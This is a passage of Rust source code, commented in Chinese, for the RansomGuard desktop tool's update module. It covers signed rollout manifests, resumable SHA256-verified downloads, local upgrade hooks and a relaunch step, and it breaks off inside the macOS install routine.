//! 在线升级检查 / Online update & signed rollout policy
//!
//! 升级规则由签名清单（`RGUP1.<载荷>.<签名>`）承载，用内置 Ed25519 公钥验签，支持：
//! - 通道（stable / beta）、最低版本、强制升级、灰度百分比
//! - 指定密钥用户：机器码白名单、授权码编号白名单、必须已激活授权
//! 清单不可用或未配置时，回退到 GitHub Releases 公共 API 做基础版本检查

use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};

use crate::core::http;
use crate::core::license;

/// 最新版本查询接口（匿名访问，GitHub 限流 60 次/小时/IP，足够日常检查）
const API_LATEST: &str = "https://api.github.com/repos/kamalyes/ransom-guard/releases/latest";
/// 下载页（无 Release 或检查失败时兜底）
pub const RELEASES_PAGE: &str = "https://github.com/kamalyes/ransom-guard/releases";
/// 签名清单前缀
pub const POLICY_PREFIX: &str = "RGUP1";

/// 发布包资产
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct ReleaseAsset {
    pub name: String,
    pub url: String,
    pub size: u64,
}

/// 新版本信息
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct UpdateInfo {
    pub current: String,
    pub latest: String,
    pub published_at: String,
    pub notes: String,
    pub page_url: String,
    pub asset: Option<ReleaseAsset>,
    /// 是否强制升级（当前版本低于清单 min_version，或清单标记 required）
    pub required: bool,
    /// 安装包 SHA256（仅签名清单下发，用于分块校验与断点续传）
    pub sha256: String,
    /// 是否来自验签清单：只有验签清单才允许应用内自动安装
    pub signed: bool,
}

/// 签名升级清单中的单平台资产
#[derive(Clone, Debug, Default, Serialize, Deserialize, PartialEq, Eq)]
pub struct PolicyAsset {
    #[serde(default)]
    pub platform: String,
    #[serde(default)]
    pub url: String,
    #[serde(default)]
    pub sha256: String,
    #[serde(default)]
    pub size: u64,
}

/// 签名升级清单
#[derive(Clone, Debug, Default, Serialize, Deserialize, PartialEq, Eq)]
pub struct Policy {
    #[serde(default)]
    pub version: String,
    #[serde(default)]
    pub channel: String,
    #[serde(default)]
    pub min_version: String,
    #[serde(default)]
    pub required: bool,
    #[serde(default)]
    pub rollout_percent: u8,
    #[serde(default)]
    pub allow_machines: Vec<String>,
    #[serde(default)]
    pub allow_serials: Vec<String>,
    #[serde(default)]
    pub require_license: bool,
    #[serde(default)]
    pub expires: String,
    #[serde(default)]
    pub notes: String,
    #[serde(default)]
    pub page_url: String,
    #[serde(default)]
    pub published_at: String,
    #[serde(default)]
    pub assets: Vec<PolicyAsset>,
    /// 是否为签名清单（解析时填充，不参与序列化）
    #[serde(skip)]
    pub signed: bool,
}

/// 升级检查上下文
#[derive(Clone, Debug, Default)]
pub struct CheckContext {
    pub current_version: String,
    pub machine: String,
    pub license_serial: Option<String>,
    pub licensed: bool,
    /// 用户选择的通道：stable / beta
    pub channel: String,
    /// 签名清单地址（为空则回退 GitHub API）
    pub manifest_url: String,
}

/// 检查结果
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum CheckResult {
    /// 已是最新
    UpToDate { latest: String },
    /// 有新版本
    Available(UpdateInfo),
    /// 清单规则不允许本次升级（指定密钥用户 / 灰度 / 通道 / 授权要求）
    Blocked { reason: String },
}

#[derive(Deserialize)]
struct ApiRelease {
    #[serde(default)]
    tag_name: String,
    #[serde(default)]
    body: Option<String>,
    #[serde(default)]
    published_at: Option<String>,
    #[serde(default)]
    html_url: Option<String>,
    #[serde(default)]
    assets: Vec<ApiAsset>,
}

#[derive(Deserialize)]
struct ApiAsset {
    #[serde(default)]
    name: String,
    #[serde(default)]
    browser_download_url: String,
    #[serde(default)]
    size: u64,
}

/// 当前平台对应的发布包关键字（与 scripts/package-release.sh 的命名保持一致）
pub fn platform_key() -> &'static str {
    #[cfg(target_os = "windows")]
    {
        "Windows-x64"
    }
    #[cfg(all(target_os = "macos", target_arch = "aarch64"))]
    {
        "macOS-arm64"
    }
    #[cfg(all(target_os = "macos", not(target_arch = "aarch64")))]
    {
        "macOS-x64"
    }
    #[cfg(not(any(target_os = "windows", target_os = "macos")))]
    {
        "Linux-x64"
    }
}

/// 去掉版本号前缀 v / V
pub fn normalize_version(v: &str) -> String {
    v.trim()
        .trim_start_matches(['v', 'V'])
        .trim()
        .to_string()
}

fn parse_version(v: &str) -> (u64, u64, u64) {
    let clean = normalize_version(v);
    let mut it = clean.split('.').map(|p| {
        p.chars()
            .take_while(|c| c.is_ascii_digit())
            .collect::<String>()
            .parse::<u64>()
            .unwrap_or(0)
    });
    (
        it.next().unwrap_or(0),
        it.next().unwrap_or(0),
        it.next().unwrap_or(0),
    )
}

/// 语义化版本比较：latest 是否比 current 更新
pub fn is_newer(latest: &str, current: &str) -> bool {
    parse_version(latest) > parse_version(current)
}

/// 机器码归一化（去分隔符、转大写），用于白名单比对
pub fn normalize_machine(s: &str) -> String {
    s.chars()
        .filter(|c| c.is_ascii_alphanumeric())
        .collect::<String>()
        .to_ascii_uppercase()
}

/// 灰度分桶：机器码哈希后落到 0–99，保证同一机器结果稳定
pub fn rollout_bucket(machine: &str) -> u8 {
    let digest = Sha256::digest(machine.as_bytes());
    let n = u32::from_be_bytes([digest[0], digest[1], digest[2], digest[3]]);
    (n % 100) as u8
}

/// 按平台关键字挑选资产（大小写不敏感）
pub fn pick_asset(assets: &[ReleaseAsset], key: &str) -> Option<ReleaseAsset> {
    let key = key.to_ascii_lowercase();
    assets
        .iter()
        .find(|a| {
            let name = a.name.to_ascii_lowercase();
            name.contains(&key) && name.ends_with(".zip")
        })
        .cloned()
}

/// 解析升级清单：`RGUP1.<载荷>.<签名>` 需通过内置公钥验签；纯 JSON 仅 debug 构建接受
pub fn parse_policy(text: &str) -> Result<Policy, String> {
    let text = text.trim();
    if let Some(rest) = text.strip_prefix(POLICY_PREFIX) {
        let rest = rest.strip_prefix('.').ok_or("清单格式非法（缺少分隔符）")?;
        let mut parts = rest.split('.');
        let payload_b64 = parts.next().unwrap_or("");
        let sig_b64 = parts.next().unwrap_or("");
        if payload_b64.is_empty() || sig_b64.is_empty() || parts.next().is_some() {
            return Err("清单格式非法（应为 RGUP1.<载荷>.<签名>）".into());
        }
        let bytes = license::verify_signed_text(payload_b64, sig_b64)?;
        let payload = String::from_utf8(bytes).map_err(|_| "清单载荷不是有效文本")?;
        let mut policy: Policy =
            serde_json::from_str(&payload).map_err(|e| format!("清单解析失败: {e}"))?;
        policy.signed = true;
        Ok(policy)
    } else if cfg!(debug_assertions) {
        // 调试构建允许未签名清单，便于本地联调；发布版必须签名，防止被中间人替换
        let policy: Policy =
            serde_json::from_str(text).map_err(|e| format!("清单解析失败: {e}"))?;
        Ok(policy)
    } else {
        Err("升级清单未签名，已拒绝使用（发布版只接受 RGUP1 签名清单）".into())
    }
}

/// 用私钥签发升级清单，返回 `RGUP1.<载荷>.<签名>`
pub fn sign_policy(private_key_b64: &str, json_text: &str) -> Result<String, String> {
    // 先按结构校验一遍，避免把错误 JSON 签成正式清单
    let _: Policy = serde_json::from_str(json_text).map_err(|e| format!("清单 JSON 非法: {e}"))?;
    let (payload, sig) = license::sign_text(private_key_b64, json_text.trim())?;
    Ok(format!("{POLICY_PREFIX}.{payload}.{sig}"))
}

fn policy_asset(policy: &Policy) -> Option<(ReleaseAsset, String)> {
    let key = platform_key().to_ascii_lowercase();
    policy
        .assets
        .iter()
        .find(|a| a.platform.to_ascii_lowercase().contains(&key) && !a.url.is_empty())
        .map(|a| {
            (
                ReleaseAsset {
                    name: a
                        .url
                        .rsplit('/')
                        .next()
                        .unwrap_or("RansomGuard.zip")
                        .to_string(),
                    url: a.url.clone(),
                    size: a.size,
                },
                a.sha256.trim().to_ascii_lowercase(),
            )
        })
}

/// 按清单规则评估本次升级是否对该用户开放
pub fn evaluate(policy: &Policy, ctx: &CheckContext) -> CheckResult {
    let latest = normalize_version(&policy.version);
    if latest.is_empty() {
        return CheckResult::Blocked {
            reason: "清单缺少版本号".into(),
        };
    }
    // 清单有效期
    if !policy.expires.trim().is_empty() {
        if let Ok(date) = chrono::NaiveDate::parse_from_str(policy.expires.trim(), "%Y-%m-%d") {
            if date < chrono::Local::now().date_naive() {
                return CheckResult::Blocked {
                    reason: format!("升级清单已于 {} 过期", policy.expires.trim()),
                };
            }
        }
    }
    // 通道：stable 用户不收 beta 清单
    let policy_channel = policy.channel.trim().to_ascii_lowercase();
    let user_channel = {
        let c = ctx.channel.trim().to_ascii_lowercase();
        if c.is_empty() {
            "stable".to_string()
        } else {
            c
        }
    };
    if policy_channel == "beta" && user_channel != "beta" {
        return CheckResult::Blocked {
            reason: "该版本属于 beta 通道，当前为 stable 通道".into(),
        };
    }
    if user_channel == "beta" && policy_channel == "stable" {
        // beta 用户也能收 stable，无需阻止
    }
    // 指定密钥用户：机器码白名单
    if !policy.allow_machines.is_empty() {
        let me = normalize_machine(&ctx.machine);
        let hit = policy
            .allow_machines
            .iter()
            .any(|m| normalize_machine(m) == me && !me.is_empty());
        if !hit {
            return CheckResult::Blocked {
                reason: "该版本定向发放，当前机器码不在白名单".into(),
            };
        }
    }
    // 指定密钥用户：授权码编号白名单
    if !policy.allow_serials.is_empty() {
        let serial = ctx.license_serial.clone().unwrap_or_default();
        let hit = !serial.is_empty()
            && policy
                .allow_serials
                .iter()
                .any(|s| s.trim().eq_ignore_ascii_case(serial.trim()));
        if !hit {
            return CheckResult::Blocked {
                reason: "该版本定向发放，当前授权码编号不在白名单".into(),
            };
        }
    }
    // 必须已激活授权
    if policy.require_license && !ctx.licensed {
        return CheckResult::Blocked {
            reason: "该版本仅向已激活授权的用户开放".into(),
        };
    }
    // 灰度：按机器码稳定分桶
    if policy.rollout_percent > 0 && policy.rollout_percent < 100 {
        let bucket = rollout_bucket(&ctx.machine);
        if bucket >= policy.rollout_percent {
            return CheckResult::Blocked {
                reason: format!(
                    "灰度发布未覆盖当前机器（分桶 {}，当前批次 {}%）",
                    bucket, policy.rollout_percent
                ),
            };
        }
    }
    // 版本判定
    if !is_newer(&latest, &ctx.current_version) {
        return CheckResult::UpToDate { latest };
    }
    let required = policy.required
        || (!policy.min_version.trim().is_empty()
            && is_newer(&policy.min_version, &ctx.current_version));
    let picked = policy_asset(policy);
    let (asset, sha256) = match picked {
        Some((a, sha)) => (Some(a), sha),
        None => (None, String::new()),
    };
    CheckResult::Available(UpdateInfo {
        current: normalize_version(&ctx.current_version),
        latest,
        published_at: if policy.published_at.trim().is_empty() {
            String::new()
        } else {
            policy.published_at.clone()
        },
        notes: policy.notes.clone(),
        page_url: if policy.page_url.trim().is_empty() {
            RELEASES_PAGE.to_string()
        } else {
            policy.page_url.clone()
        },
        asset,
        required,
        sha256,
        signed: policy.signed,
    })
}

fn api_check(ctx: &CheckContext) -> Result<CheckResult, String> {
    let resp = http::get(
        API_LATEST,
        &[
            ("Accept", "application/vnd.github+json"),
            ("X-GitHub-Api-Version", "2022-11-28"),
        ],
        512 * 1024,
    )?;
    if resp.status == 404 {
        return Ok(CheckResult::UpToDate {
            latest: normalize_version(&ctx.current_version),
        });
    }
    if resp.status != 200 {
        return Err(format!("GitHub 返回 HTTP {}", resp.status));
    }
    let api: ApiRelease = resp.json()?;
    let latest = normalize_version(&api.tag_name);
    if latest.is_empty() || !is_newer(&latest, &ctx.current_version) {
        return Ok(CheckResult::UpToDate { latest });
    }
    let assets: Vec<ReleaseAsset> = api
        .assets
        .into_iter()
        .map(|a| ReleaseAsset {
            name: a.name,
            url: a.browser_download_url,
            size: a.size,
        })
        .collect();
    Ok(CheckResult::Available(UpdateInfo {
        current: normalize_version(&ctx.current_version),
        latest,
        published_at: api.published_at.unwrap_or_default(),
        notes: api.body.unwrap_or_default(),
        page_url: api
            .html_url
            .filter(|u| !u.is_empty())
            .unwrap_or_else(|| RELEASES_PAGE.to_string()),
        asset: pick_asset(&assets, platform_key()),
        required: false,
        // GitHub API 不提供逐资产校验值，只能跳转下载页手动安装
        sha256: String::new(),
        signed: false,
    }))
}

/// 检查更新：配置了签名清单则按规则评估，否则回退 GitHub Releases API
pub fn check_with_context(ctx: &CheckContext) -> Result<CheckResult, String> {
    if ctx.manifest_url.trim().is_empty() {
        return api_check(ctx);
    }
    let resp = http::get(ctx.manifest_url.trim(), &[], 512 * 1024)?;
    if resp.status != 200 {
        return Err(format!("升级清单返回 HTTP {}", resp.status));
    }
    let policy = parse_policy(&resp.text())?;
    Ok(evaluate(&policy, ctx))
}

/// 用系统默认浏览器打开下载页
pub fn open_releases_page(url: &str) -> Result<(), String> {
    let url = if url.is_empty() { RELEASES_PAGE } else { url };
    #[cfg(target_os = "macos")]
    let out = std::process::Command::new("open").arg(url).spawn();
    #[cfg(target_os = "windows")]
    let out = std::process::Command::new("cmd")
        .args(["/C", "start", "", url])
        .spawn();
    #[cfg(not(any(target_os = "macos", target_os = "windows")))]
    let out = std::process::Command::new("xdg-open").arg(url).spawn();
    out.map(|_| ()).map_err(|e| format!("打开浏览器失败: {e}"))
}

// ===== 应用内平滑升级：断点续传 → SHA256 校验 → 前后 hook → 覆盖安装 =====

/// 升级阶段（界面阶段条与文案共用）
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Phase {
    Preparing,
    Downloading,
    Verifying,
    PreHook,
    Installing,
    PostHook,
    Done,
    Failed,
}

impl Phase {
    /// 阶段文案
    pub fn label(self) -> &'static str {
        match self {
            Phase::Preparing => "准备升级",
            Phase::Downloading => "下载安装包",
            Phase::Verifying => "校验安装包",
            Phase::PreHook => "执行升级前 hook",
            Phase::Installing => "覆盖安装",
            Phase::PostHook => "执行升级后 hook",
            Phase::Done => "升级完成",
            Phase::Failed => "升级失败",
        }
    }

    /// 阶段条序号：0 下载 / 1 校验 / 2 安装 / 3 完成
    pub fn step(self) -> usize {
        match self {
            Phase::Preparing | Phase::Downloading => 0,
            Phase::Verifying => 1,
            Phase::PreHook | Phase::Installing | Phase::PostHook => 2,
            Phase::Done => 3,
            Phase::Failed => 0,
        }
    }
}

/// 升级进度快照（后台线程写入，界面只读）
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Progress {
    pub phase: Phase,
    pub from_version: String,
    pub to_version: String,
    pub downloaded: u64,
    pub total: u64,
    /// 实时下载速度（字节/秒）
    pub speed_bps: u64,
    pub message: String,
    /// 安装与 hook 全部完成，等待重启
    pub done: bool,
}

impl Progress {
    pub fn new(from_version: &str, to_version: &str) -> Self {
        Self {
            phase: Phase::Preparing,
            from_version: normalize_version(from_version),
            to_version: normalize_version(to_version),
            downloaded: 0,
            total: 0,
            speed_bps: 0,
            message: "准备升级".into(),
            done: false,
        }
    }

    /// 下载进度比例（0–1），未拿到总大小时为 0
    pub fn fraction(&self) -> f32 {
        if self.phase == Phase::Done {
            return 1.0;
        }
        if self.total == 0 {
            return 0.0;
        }
        (self.downloaded.min(self.total) as f32 / self.total as f32).clamp(0.0, 1.0)
    }

    /// 剩余秒数（速度未知时返回 0）
    pub fn eta_secs(&self) -> u64 {
        if self.speed_bps == 0 || self.total <= self.downloaded {
            return 0;
        }
        (self.total - self.downloaded) / self.speed_bps
    }
}

/// 升级可选项：只来自本地配置，签名清单无法下发 hook
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct UpgradeOptions {
    pub pre_hook: String,
    pub post_hook: String,
    /// 安装完成后自动拉起界面（安装脚本会结束当前进程，由独立子进程延时打开）
    pub launch_ui_after: bool,
}

/// 下载缓存目录：安装包与断点分片都在这里，可随时安全清理
pub fn download_dir() -> std::path::PathBuf {
    crate::config::paths::config_dir().join("updates")
}

/// 清理下载缓存，返回释放的字节数
pub fn clean_cache() -> u64 {
    let mut freed = 0u64;
    if let Ok(entries) = std::fs::read_dir(download_dir()) {
        for entry in entries.flatten() {
            let path = entry.path();
            if path.is_file() {
                freed += entry.metadata().map(|m| m.len()).unwrap_or(0);
                let _ = std::fs::remove_file(&path);
            }
        }
    }
    freed
}

/// 是否为本平台的合法 SHA256（64 位十六进制）
pub fn is_sha256_hex(s: &str) -> bool {
    s.trim().len() == 64 && s.trim().chars().all(|c| c.is_ascii_hexdigit())
}

/// 当前平台是否支持应用内覆盖安装
pub fn install_supported() -> bool {
    cfg!(any(target_os = "macos", target_os = "windows"))
}

/// 是否允许应用内自动安装：必须来自验签清单且带 SHA256
pub fn installable(info: &UpdateInfo) -> bool {
    install_supported() && info.signed && info.asset.is_some() && is_sha256_hex(&info.sha256)
}

fn part_paths(dest: &std::path::Path) -> (std::path::PathBuf, std::path::PathBuf) {
    let mut part = dest.as_os_str().to_os_string();
    part.push(".part");
    let mut meta = dest.as_os_str().to_os_string();
    meta.push(".part.json");
    (std::path::PathBuf::from(part), std::path::PathBuf::from(meta))
}

/// 分片可复用起始偏移：元数据不匹配或分片大于目标（已损坏）时从 0 重下
fn resume_offset(meta_ok: bool, part_len: u64, expected: u64) -> u64 {
    if !meta_ok {
        return 0;
    }
    if expected > 0 {
        if part_len > expected {
            return 0;
        }
        if part_len == expected {
            return expected;
        }
    }
    part_len
}

/// 安装包文件名收敛：只保留安全字符，避免路径穿越
fn safe_file_name(name: &str, version: &str) -> String {
    let base = name.rsplit(['/', '\\']).next().unwrap_or(name).trim();
    let cleaned: String = base
        .chars()
        .filter(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.'))
        .collect();
    if cleaned.is_empty() || cleaned == "." || cleaned == ".." {
        format!("RansomGuard-{}.zip", normalize_version(version))
    } else {
        cleaned
    }
}

fn hex_digest(bytes: &[u8]) -> String {
    bytes.iter().map(|b| format!("{b:02x}")).collect()
}

fn fmt_bytes(n: u64) -> String {
    const UNITS: [&str; 4] = ["B", "KB", "MB", "GB"];
    let mut v = n as f64;
    let mut i = 0;
    while v >= 1024.0 && i < UNITS.len() - 1 {
        v /= 1024.0;
        i += 1;
    }
    if i == 0 {
        format!("{n} B")
    } else {
        format!("{v:.1} {}", UNITS[i])
    }
}

fn tail(s: &str, max_chars: usize) -> String {
    let chars: Vec<char> = s.chars().collect();
    if chars.len() <= max_chars {
        return s.trim().to_string();
    }
    chars[chars.len() - max_chars..]
        .iter()
        .collect::<String>()
        .trim()
        .to_string()
}

#[derive(Serialize, Deserialize)]
struct PartMeta {
    url: String,
    sha256: String,
}

/// 断点续传下载安装包：边下边算 SHA256，完成后校验并落盘为正式文件
///
/// 分片与校验值绑定（URL / SHA256 变化即丢弃），校验失败会清理分片，避免坏缓存被反复复用
pub fn download_asset(
    url: &str,
    dest: &std::path::Path,
    sha256: &str,
    size: u64,
    base: &Progress,
    on_progress: &mut dyn FnMut(Progress),
) -> Result<u64, String> {
    use std::cell::Cell;
    use std::io::{Read, Seek, Write};
    use std::time::Instant;

    if url.trim().is_empty() {
        return Err("安装包下载地址为空".into());
    }
    let expected = sha256.trim().to_ascii_lowercase();
    if !is_sha256_hex(&expected) {
        return Err("安装包缺少合法的 SHA256 校验值，已拒绝下载".into());
    }
    if let Some(dir) = dest.parent() {
        std::fs::create_dir_all(dir).map_err(|e| format!("创建下载目录失败: {e}"))?;
    }
    let (part, meta_path) = part_paths(dest);
    let meta_ok = std::fs::read_to_string(&meta_path)
        .ok()
        .and_then(|t| serde_json::from_str::<PartMeta>(&t).ok())
        .map(|m| m.url == url.trim() && m.sha256 == expected)
        .unwrap_or(false);
    let part_len = std::fs::metadata(&part).map(|m| m.len()).unwrap_or(0);
    let mut offset = resume_offset(meta_ok, part_len, size);
    if offset == 0 && part.exists() {
        let _ = std::fs::remove_file(&part);
    }
    let meta = PartMeta {
        url: url.trim().to_string(),
        sha256: expected.clone(),
    };
    let _ = std::fs::write(
        &meta_path,
        serde_json::to_vec(&meta).unwrap_or_default(),
    );

    let mut emit = |phase: Phase, downloaded: u64, total: u64, speed: u64, message: String| {
        let mut p = base.clone();
        p.phase = phase;
        p.downloaded = downloaded;
        p.total = total.max(downloaded);
        p.speed_bps = speed;
        p.message = message;
        on_progress(p);
    };

    // 续传：先对已有分片做一次 SHA256，保证最终摘要覆盖全部字节
    let mut hasher = Sha256::new();
    if offset > 0 {
        let mut f = std::fs::File::open(&part).map_err(|e| format!("读取断点分片失败: {e}"))?;
        let mut buf = vec![0u8; 128 * 1024];
        let mut read = 0u64;
        loop {
            let n = f
                .read(&mut buf)
                .map_err(|e| format!("读取断点分片失败: {e}"))?;
            if n == 0 {
                break;
            }
            hasher.update(&buf[..n]);
            read += n as u64;
        }
        if read != offset {
            offset = 0;
            hasher = Sha256::new();
            let _ = std::fs::remove_file(&part);
        }
        emit(
            Phase::Downloading,
            offset,
            if size > 0 { size } else { 0 },
            0,
            format!("发现本地断点 {}，从断点续传", fmt_bytes(offset)),
        );
    }

    let mut downloaded = offset;
    let mut total = if size > 0 { size } else { 0 };
    if offset < total || total == 0 {
        let mut file = std::fs::OpenOptions::new()
            .create(true)
            .write(true)
            .append(offset > 0)
            .truncate(offset == 0)
            .open(&part)
            .map_err(|e| format!("创建分片文件失败: {e}"))?;
        let range = format!("bytes={offset}-");
        let headers: Vec<(&str, &str)> = if offset > 0 {
            vec![("Range", range.as_str())]
        } else {
            Vec::new()
        };
        let status = Cell::new(0u16);
        let total_cell = Cell::new(total);
        let downloaded_cell = Cell::new(offset);
        let speed_cell = Cell::new(0u64);
        let mut window_start = Instant::now();
        let mut window_bytes = offset;
        let mut last_emit = Instant::now() - std::time::Duration::from_millis(150);
        let mut restarted = false;
        let mut write_err: Option<String> = None;
        let resume_from = offset;
        http::get_stream(
            url.trim(),
            &headers,
            8 * 1024 * 1024 * 1024,
            |s, len| {
                status.set(s);
                if size == 0 {
                    match s {
                        206 => total_cell.set(resume_from + len.unwrap_or(0)),
                        200 => total_cell.set(len.unwrap_or(0)),
                        _ => {}
                    }
                }
            },
            |chunk| {
                let st = status.get();
                if st != 200 && st != 206 {
                    return false;
                }
                // 服务端忽略 Range：旧分片不能追加，直接截断重写整包
                if st == 200 && resume_from > 0 && !restarted {
                    restarted = true;
                    let _ = file.set_len(0);
                    let _ = file.seek(std::io::SeekFrom::Start(0));
                    downloaded_cell.set(0);
                    window_bytes = 0;
                    window_start = Instant::now();
                    hasher = Sha256::new();
                }
                if let Err(e) = file.write_all(chunk) {
                    write_err = Some(format!("写入安装包失败: {e}"));
                    return false;
                }
                hasher.update(chunk);
                let now = Instant::now();
                let done = downloaded_cell.get() + chunk.len() as u64;
                downloaded_cell.set(done);
                let elapsed = now.duration_since(window_start).as_secs_f64();
                if elapsed >= 0.3 {
                    let delta = done.saturating_sub(window_bytes);
                    speed_cell.set((delta as f64 / elapsed) as u64);
                    window_start = now;
                    window_bytes = done;
                }
                if now.duration_since(last_emit) >= std::time::Duration::from_millis(120) {
                    last_emit = now;
                    let total_now = total_cell.get().max(done);
                    emit(
                        Phase::Downloading,
                        done,
                        total_now,
                        speed_cell.get(),
                        format!("已下载 {} / {}", fmt_bytes(done), fmt_bytes(total_now)),
                    );
                }
                true
            },
        )?;
        if let Some(e) = write_err {
            return Err(e);
        }
        let st = status.get();
        if st != 200 && st != 206 {
            let _ = std::fs::remove_file(&part);
            let _ = std::fs::remove_file(&meta_path);
            return Err(format!("下载安装包失败：HTTP {st}"));
        }
        let _ = file.flush();
        drop(file);
        downloaded = std::fs::metadata(&part).map(|m| m.len()).unwrap_or(0);
        total = total_cell.get();
        if total > 0 && downloaded != total {
            emit(
                Phase::Downloading,
                downloaded,
                total,
                0,
                format!("下载不完整（{downloaded}/{total} 字节），已保留断点"),
            );
            return Err(format!(
                "下载不完整（{downloaded}/{total} 字节），已保留断点，重试将自动续传"
            ));
        }
    }

    emit(
        Phase::Verifying,
        downloaded,
        downloaded.max(total),
        0,
        "正在校验安装包 SHA256".into(),
    );
    let digest = hex_digest(&hasher.finalize());
    if digest != expected {
        // 分片可能被改坏或与服务端版本不一致，直接清理，下一次从头下载
        let _ = std::fs::remove_file(&part);
        let _ = std::fs::remove_file(&meta_path);
        return Err(format!(
            "安装包校验失败（期望 {expected}，实际 {digest}），已清理本地缓存分片"
        ));
    }
    std::fs::rename(&part, dest).map_err(|e| format!("保存安装包失败: {e}"))?;
    let _ = std::fs::remove_file(&meta_path);
    Ok(downloaded)
}

/// 升级 hook 是否合法：必须是已存在的本地脚本绝对路径（不接受命令行与 URL）
pub fn is_hook_script(path: &str) -> bool {
    let p = std::path::Path::new(path.trim());
    p.is_absolute() && p.is_file()
}

fn hook_command(path: &std::path::Path) -> std::process::Command {
    use std::process::Command;
    let ext = path
        .extension()
        .and_then(|e| e.to_str())
        .unwrap_or("")
        .to_ascii_lowercase();
    #[cfg(target_os = "windows")]
    {
        if ext == "ps1" {
            let mut c = Command::new("powershell");
            c.args(["-NoProfile", "-ExecutionPolicy", "Bypass", "-File"])
                .arg(path);
            return c;
        }
        if ext == "cmd" || ext == "bat" {
            let mut c = Command::new("cmd");
            c.arg("/C").arg(path);
            return c;
        }
    }
    #[cfg(not(target_os = "windows"))]
    {
        if ext == "sh" || ext == "bash" || ext == "zsh" {
            let shell = if ext == "zsh" { "zsh" } else { "bash" };
            let mut c = Command::new(shell);
            c.arg(path);
            return c;
        }
    }
    let _ = ext;
    Command::new(path)
}

/// 执行升级 hook：注入 RG_* 环境变量，超时强制结束，失败返回退出码与输出尾部
pub fn run_hook(
    stage: &str,
    hook: &str,
    env: &[(&str, String)],
    timeout: std::time::Duration,
) -> Result<String, String> {
    use std::process::Stdio;
    let hook = hook.trim();
    if hook.is_empty() {
        return Ok(String::new());
    }
    if !is_hook_script(hook) {
        return Err(format!(
            "{stage} hook 必须是已存在的本地脚本绝对路径（不支持命令行与 URL）: {hook}"
        ));
    }
    let mut cmd = hook_command(std::path::Path::new(hook));
    cmd.env("RG_STAGE", stage);
    for (k, v) in env {
        cmd.env(k, v);
    }
    cmd.stdin(Stdio::null())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped());
    let mut child = cmd
        .spawn()
        .map_err(|e| format!("启动 {stage} hook 失败: {e}"))?;
    let deadline = std::time::Instant::now() + timeout;
    loop {
        match child.try_wait() {
            Ok(Some(_)) => break,
            Ok(None) => {
                if std::time::Instant::now() >= deadline {
                    let _ = child.kill();
                    let _ = child.wait();
                    return Err(format!("{stage} hook 超时（{} 秒）已终止", timeout.as_secs()));
                }
                std::thread::sleep(std::time::Duration::from_millis(80));
            }
            Err(e) => return Err(format!("等待 {stage} hook 失败: {e}")),
        }
    }
    let out = child
        .wait_with_output()
        .map_err(|e| format!("读取 {stage} hook 输出失败: {e}"))?;
    let text = format!(
        "{}{}",
        String::from_utf8_lossy(&out.stdout),
        String::from_utf8_lossy(&out.stderr)
    );
    let text = text.trim().to_string();
    if !out.status.success() {
        return Err(format!(
            "{stage} hook 退出码 {:?}: {}",
            out.status.code(),
            tail(&text, 400)
        ));
    }
    Ok(text)
}

fn find_file(dir: &std::path::Path, name: &str, depth: usize) -> Option<std::path::PathBuf> {
    if depth == 0 {
        return None;
    }
    let mut subdirs = Vec::new();
    for entry in std::fs::read_dir(dir).ok()?.flatten() {
        let path = entry.path();
        if path.file_name().and_then(|n| n.to_str()) == Some(name) {
            return Some(path);
        }
        if path.is_dir() {
            subdirs.push(path);
        }
    }
    subdirs
        .into_iter()
        .find_map(|d| find_file(&d, name, depth - 1))
}

#[cfg(target_os = "macos")]
fn shell_quote(path: &std::path::Path) -> String {
    let s = path.display().to_string();
    format!("'{}'", s.replace('\'', "'\\''"))
}

#[cfg(target_os = "macos")]
fn apple_escape(s: &str) -> String {
    s.replace('\\', "\\\\").replace('"', "\\\"")
}

/// 安装脚本会结束当前进程，界面交给独立子进程延时拉起，避免升级后桌面空窗
fn spawn_delayed_launcher(delay_secs: u64) {
    let Some(target) = crate::platform::autostart::installed_gui() else {
        return;
    };
    #[cfg(target_os = "macos")]
    {
        let app = if target.extension().and_then(|e| e.to_str()) == Some("app") {
            target
        } else {
            target.parent().map(|p| p.to_path_buf()).unwrap_or(target)
        };
        let cmd = format!("sleep {delay_secs}; open {}", shell_quote(&app));
        let _ = std::process::Command::new("sh")
            .args(["-c", &cmd])
            .stdin(std::process::Stdio::null())
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .spawn();
    }
    #[cfg(target_os = "windows")]
    {
        let ps = format!(
            "Start-Sleep -Seconds {delay_secs}; Start-Process -FilePath '{}'",
            target.display().to_string().replace('\'', "''")
        );
        let _ = std::process::Command::new("powershell")
            .args(["-NoProfile", "-WindowStyle", "Hidden", "-Command", &ps])
            .stdin(std::process::Stdio::null())
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .spawn();
    }
    #[cfg(not(any(target_os = "macos", target_os = "windows")))]
    {
        let _ = delay_secs;
        let _ = target;
    }
}

/// 解压安装包并请求管理员权限覆盖安装（macOS 走 install-macos.sh，Windows 走 install-windows.ps1）
///
/// 升级后 hook 内嵌在同一次提权命令里执行：安装脚本会结束旧进程，必须由提权 shell 继续接棒
pub fn install_package(
    zip: &std::path::Path,
    post_hook: &str,
    launch_ui_after: bool,
    env: &[(&str, String)],
    on_progress: &mut dyn FnMut(Progress),
    base: &Progress,
) -> Result<String, String> {
    use std::process::Command;
    let mut p = base.clone();
    p.phase = Phase::Installing;
    p.message = if post_hook.trim().is_empty() {
        "正在解压并请求管理员权限覆盖安装".into()
    } else {
        "正在解压、请求管理员权限覆盖安装并执行升级后 hook".into()
    };
    on_progress(p);
    if launch_ui_after {
        // 必须在提权安装前启动：安装脚本随时会结束当前进程
        spawn_delayed_launcher(25);
    }
    #[cfg(target_os = "macos")]
    {
        let dir = std::env::temp_dir().join(format!("ransom-guard-install-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).map_err(|e| format!("创建临时目录失败: {e}"))?;
        let st = Command::new("ditto")
            .arg("-x")
            .arg("-k")
            .arg(zip)
            .arg(&dir)
            .status()
            .map_err(|e| format!("解压安装包失败: {e}"))?;
        if !st.success() {
